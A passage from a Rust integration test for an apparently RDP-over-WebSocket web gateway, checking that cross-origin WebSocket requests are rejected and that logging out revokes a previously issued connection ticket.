        .send()
        .await
        .unwrap();
    assert_eq!(cross_origin_ws.status(), Http::FORBIDDEN);

    // 7. Logout immediately revokes the previously issued ticket (subsequent WS request returns 401).
    let logout_resp = sess.post("/api/auth/logout").send().await.unwrap();
    assert_eq!(logout_resp.status(), Http::OK);

    let revoked_ws = sess
        .client
        .get(format!(
            "{base}/api/servers/win-rdp-direct/rdp-ws?ticket={ticket}"
        ))
        .header("Origin", &base)
        .send()
        .await
        .unwrap();
    assert_eq!(revoked_ws.status(), Http::UNAUTHORIZED);

    web.abort();
}
